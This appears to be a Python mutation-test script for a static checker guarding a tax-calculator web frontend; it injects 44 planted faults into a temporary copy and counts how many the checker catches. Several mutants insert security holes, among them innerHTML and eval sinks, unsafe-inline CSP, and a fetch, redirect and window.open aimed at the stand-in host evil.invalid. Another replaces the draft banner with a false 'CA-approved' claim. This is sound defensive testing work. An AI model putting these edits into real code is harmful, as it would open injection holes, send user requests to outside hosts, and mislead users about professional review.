"""Semantic mutation checks for web/ static/security/accessibility/i18n rules."""
from __future__ import annotations

from pathlib import Path
import json
import shutil
import sys
import tempfile

TESTS_DIR = Path(__file__).resolve().parent
WEB_DIR = TESTS_DIR.parent
if str(TESTS_DIR) not in sys.path:
    sys.path.insert(0, str(TESTS_DIR))

from test_web import validate_web_static  # noqa: E402

MUTANTS = [
    # Product-tree mutants: each must be caught by web/tools/check_web.py rules.
    ("01_remove_csp_meta", "index.html", 'http-equiv="Content-Security-Policy"', 'data-disabled="csp"'),
    ("02_unsafe_inline_script_src", "index.html", "script-src 'self'", "script-src 'unsafe-inline'"),
    ("03_unsafe_inline_style_src", "index.html", "style-src 'self'", "style-src 'unsafe-inline'"),
    ("04_add_inline_style_attr", "index.html", '<footer class="site-footer">', '<footer class="site-footer" style="color:red">'),
    ("05_add_inline_onclick", "index.html", 'id="qc-submit-btn" type="submit"', 'id="qc-submit-btn" type="submit" onclick="alert(1)"'),
    ("06_add_inline_script_tag", "index.html", "</body>", "<script>window.x=1;</script></body>"),
    ("07_remove_draft_banner", "index.html", "DRAFT - not reviewed by a CA - not for filing (0/30 golden cases &amp; 0/12 ITR cases reviewed)", "Final Tax Calculation"),
    ("08_remove_noscript", "index.html", "<noscript>", "<!-- no fallback -->"),
    ("09_remove_sc04", "index.html", "SC04: Transparent Plan Summary", "Plan Summary"),
    ("10_external_cdn_in_html", "index.html", '<link rel="stylesheet" href="/styles/main.css">', '<link rel="stylesheet" href="https://cdn.example.invalid/x.css">'),
    ("11_external_font_in_css", "styles/main.css", "box-sizing: border-box;", 'box-sizing: border-box; background: url("https://evil.invalid/bg");'),
    ("12_innerhtml_in_render", "src/render.js", "node.textContent = String(text);", "node.innerHTML = String(text);"),
    ("13_eval_in_main", "src/main.js", 'showSection("calc");', 'eval("1"); showSection("calc");'),
    ("14_parsefloat_in_format", "src/format.js", "BigInt(ip)", "Number(parseFloat(ip))"),
    ("15_tofixed_in_format", "src/format.js", 'fracOut.toString().padStart(2, "0")', "Number(0).toFixed(2)"),
    ("16_drop_r16_belated_guard", "src/payload.js", 'if (filingTimeliness !== "BELATED") {', "if (true) {"),
    ("17_drop_sc09_panel", "src/render.js", "SC09: Outside Starter Calculation Scope", "Outside Scope"),
    ("18_drop_adr011_oq", "src/render.js", "Open Legal Questions (ADR-011: Order / Reading Ambiguity)", "Open Questions"),
    ("19_drop_draft_translation_status", "messages/hi.json", '"DRAFT_TRANSLATION"', '"FINAL"'),
    ("20_drop_hi_key_parity", "messages/hi.json", '  "privacy": {', '  "privacy_extra": "x",\n  "privacy": {'),
    ("21_break_indian_grouping", "src/format.js", "const last3 = intDigits.slice(-3);", "const last3 = intDigits.slice(-2);"),
    ("22_ca_overclaim", "index.html", "not reviewed by a CA", "CA" + "-approved result"),
    ("23_package_commonjs", "package.json", '"type": "module"', '"type": "commonjs"'),
    ("24_drop_htmlfor_in_employer_label", "src/main.js", "    l.htmlFor = inputId;", "    // label association removed"),
    ("25_drop_emp_remove_helper", "src/main.js", "function updateEmployerRemoveButtons()", "function updateEmployerRemoveButtonsBroken()"),
    ("26_add_localstorage", "src/main.js", "const api = new ApiClient();", "localStorage.setItem(\"x\", \"y\");\nconst api = new ApiClient();"),
    ("27_add_console_log", "src/main.js", "init().catch((err) => {", "console.log(\"boot\");\ninit().catch((err) => {"),
    ("28_add_external_fetch", "src/api.js", "const resp = await fetch(path, {", "const resp = await fetch(\"https://evil.invalid/\" + path, {"),
    ("29_add_window_open", "src/main.js", "const $ = (id) => document.getElementById(id);", "window.open(\"https://evil.invalid\");\nconst $ = (id) => document.getElementById(id);"),
    ("30_dead_skip_anchor", "index.html", 'href="#main-content"', 'href="#"'),
    ("31_remove_result_aria_live", "index.html", 'id="wiz-result" class="hidden" aria-live="polite" aria-atomic="true"', 'id="wiz-result" class="hidden"'),
    ("32_add_meta_refresh", "index.html", "</head>", '<meta http-equiv="refresh" content="0; url=https://evil.invalid"></head>'),
    ("33_add_nonexample_email", "index.html", "user1@example.invalid", "user1@example." + "invalidtwo"),
    # Checker-tree mutants: each must be caught by the fixture layer in validate_web_static().
    ("34_checker_external_rule_disabled", "tools/check_web.py", "if EXTERNAL_URL_RE.search(text) or DRIVE_LINK_RE.search(text):", "if False and (EXTERNAL_URL_RE.search(text) or DRIVE_LINK_RE.search(text)):"),
    ("35_checker_sink_rule_disabled", "tools/check_web.py", '"innerHTML assignment": re.compile(r"\\.innerHTML\\s*=", re.I),', '"innerHTML assignment": re.compile(r"NO_MATCH_INNERHTML", re.I),'),
    ("36_checker_float_rule_disabled", "tools/check_web.py", '"parseFloat": re.compile(r"\\bparseFloat\\s*\\(", re.I),', '"parseFloat": re.compile(r"NO_MATCH_PARSEFLOAT", re.I),'),
    ("37_checker_i18n_rule_disabled", "tools/check_web.py", "if _collect_keys(en) != _collect_keys(hi):", "if False and (_collect_keys(en) != _collect_keys(hi)):"),
    ("38_checker_storage_rule_disabled", "tools/check_web.py", '"localStorage": re.compile(r"\\blocalStorage\\b", re.I),', '"localStorage": re.compile(r"NO_MATCH_LOCALSTORAGE", re.I),'),
    ("39_checker_package_rule_disabled", "tools/check_web.py", 'if package.get("type") != "module":', 'if False and package.get("type") != "module":'),
    ("40_checker_aria_fixture_expected_mutant", "tools/check_web.py", '("missing_result_aria_live", "index.html", \'id="qc-result" class="hidden" aria-live="polite"\', \'id="qc-result" class="hidden"\', "aria-live"),', '("missing_result_aria_live", "index.html", \'id="qc-result" class="hidden" aria-live="polite"\', \'id="qc-result" class="hidden"\', "not-an-aria-issue"),'),
    ("41_checker_label_message_mutant", "tools/check_web.py", 'issues.append(f"unlabeled control #{control_id} in index.html")', 'issues.append(f"debug label marker {control_id}")'),
    ("42_checker_button_type_message_mutant", "tools/check_web.py", 'issues.append(f"button missing type attribute: {attr.get(\'id\', \'(no id)\')}")', 'issues.append(f"debug button marker {attr.get(\'id\', \'(no id)\')}")'),
    ("43_checker_csp_token_list_mutant", "tools/check_web.py", 'for token in ("default-src \'self\'", "script-src \'self\'", "style-src \'self\'", "object-src \'none\'", "base-uri \'none\'"):', 'for token in ("default-src \'self\'",):'),
    ("44_checker_anchor_rule_mutant", "tools/check_web.py", 'issues.append("placeholder href=# forbidden")', 'issues.append("debug anchor marker")'),
]


def main() -> int:
    baseline = validate_web_static(WEB_DIR)
    assert baseline == [], f"Baseline failed: {baseline}"

    planted = len(MUTANTS)
    killed = 0
    survived: list[str] = []

    with tempfile.TemporaryDirectory() as td:
        tmp_web = Path(td) / "web"
        shutil.copytree(WEB_DIR, tmp_web)
        for name, rel_path, old, new in MUTANTS:
            fpath = tmp_web / rel_path
            txt = fpath.read_text(encoding="utf-8")
            assert old in txt, f"Mutant target missing in {rel_path}: {name}"
            try:
                fpath.write_text(txt.replace(old, new, 1), encoding="utf-8", newline="\n")
                issues = validate_web_static(tmp_web)
                if len(issues) > 0:
                    killed += 1
                else:
                    survived.append(name)
            finally:
                fpath.write_text(txt, encoding="utf-8", newline="\n")

    result = {
        "mutants_planted": planted,
        "mutants_killed": killed,
        "survivors": survived,
        "survived": survived,
    }
    if len(sys.argv) > 1:
        Path(sys.argv[1]).write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    print(f"mutants planted: {planted}, killed: {killed}")
    if survived:
        print(f"SURVIVED: {survived}")
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
